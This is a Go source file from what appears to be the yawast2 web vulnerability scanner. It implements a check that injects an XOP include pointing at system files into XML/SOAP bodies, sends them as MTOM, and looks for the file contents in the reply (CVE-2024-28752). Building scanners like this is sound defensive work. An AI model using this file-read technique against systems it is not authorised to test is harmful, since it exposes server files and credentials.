package xxe

import (
	"context"
	"encoding/base64"
	"net/http"
	"regexp"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

// xopBoundary separates the one part of an XOP package yawast sends.
const xopBoundary = "yawast-xop-boundary"

// base64Run is a run of base64 long enough to hold a file's first line.
var base64Run = regexp.MustCompile(`[A-Za-z0-9+/]{16,}={0,2}`)

// xopInclude returns the point's XML body with an XOP include of uri in
// place of its element's text: an MTOM (XOP) service fetches the
// include's href as the element's binary content (Apache CXF's Aegis
// binding before 3.5.8, 3.6.3 and 4.0.4, CVE-2024-28752, takes any URL),
// where a DOCTYPE would be refused.
func xopInclude(p inject.Point, uri string) string {
	doc := p.XML
	if p.XMLSpan[1] > len(doc) || p.XMLSpan[0] > p.XMLSpan[1] {
		return ""
	}
	return string(doc[:p.XMLSpan[0]]) + `<xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="` + uri + `"/>` +
		string(doc[p.XMLSpan[1]:])
}

// sendXOP posts body as the root part of an XOP package (MTOM).
func sendXOP(ctx context.Context, env *engine.Env, p inject.Point, body string) (*httpx.Exchange, error) {
	inner := p.XMLType
	if inner == "" || strings.Contains(inner, ";") {
		inner = strings.TrimSpace(strings.SplitN(inner+";", ";", 2)[0])
	}
	if inner == "" {
		inner = "text/xml"
	}
	pkg := "--" + xopBoundary + "\r\n" +
		`Content-Type: application/xop+xml; charset=UTF-8; type="` + inner + `"` + "\r\n" +
		"Content-Transfer-Encoding: 8bit\r\nContent-ID: <root.yawast>\r\n\r\n" + body + "\r\n--" + xopBoundary + "--\r\n"
	req, err := http.NewRequestWithContext(ctx, strings.ToUpper(p.Method), p.URL.String(), strings.NewReader(pkg))
	if err != nil {
		return nil, err
	}
	for k, vs := range p.Header {
		req.Header[http.CanonicalHeaderKey(k)] = append([]string(nil), vs...)
	}
	req.Header.Set("Content-Type", `multipart/related; type="application/xop+xml"; start="<root.yawast>"; start-info="`+inner+
		`"; boundary=`+xopBoundary)
	return env.HTTP.Do(req)
}

// fileIn finds t's content in body, as written or base64-encoded (an XOP
// include's content is binary, which the service sends back as base64).
func fileIn(t file, body []byte) (string, bool) {
	if m := t.re.Find(body); m != nil {
		return string(m), false
	}
	for _, run := range base64Run.FindAll(body, 50) {
		dec, err := base64.StdEncoding.DecodeString(string(run))
		if err != nil {
			// A run cut mid-group: decode what is whole.
			n := len(run) / 4 * 4
			if dec, err = base64.StdEncoding.DecodeString(strings.TrimRight(string(run[:n]), "=")); err != nil {
				continue
			}
		}
		if m := t.re.Find(dec); m != nil {
			return string(m), true
		}
	}
	return "", false
}

// xop sends the point's XML body as an XOP package whose element holds an
// include of each system file: the file in the answer (or base64 of it)
// is the finding. Only XML bodies (SOAP among them) carry it.
func xop(ctx context.Context, env *engine.Env, c carrier, targets []file) *finding.Finding {
	if c.technique != "xml-body" {
		return nil
	}
	for _, t := range targets {
		body := xopInclude(c.p, t.uri)
		if body == "" {
			return nil
		}
		ex, err := sendXOP(ctx, env, c.p, body)
		if err != nil {
			continue
		}
		m, encoded := fileIn(t, ex.Body)
		if m == "" {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = body
		ev.Highlight = m
		how := "an XOP include in the element, sent as MTOM, made the service read the file"
		if encoded {
			how += " (answered base64-encoded)"
			ev.Highlight = ""
		}
		ev.Data = map[string]string{"technique": "xop-include", "file": t.name, "how": how, "found": m}
		return &finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain, Location: c.location(), Evidence: ev}
	}
	return nil
}
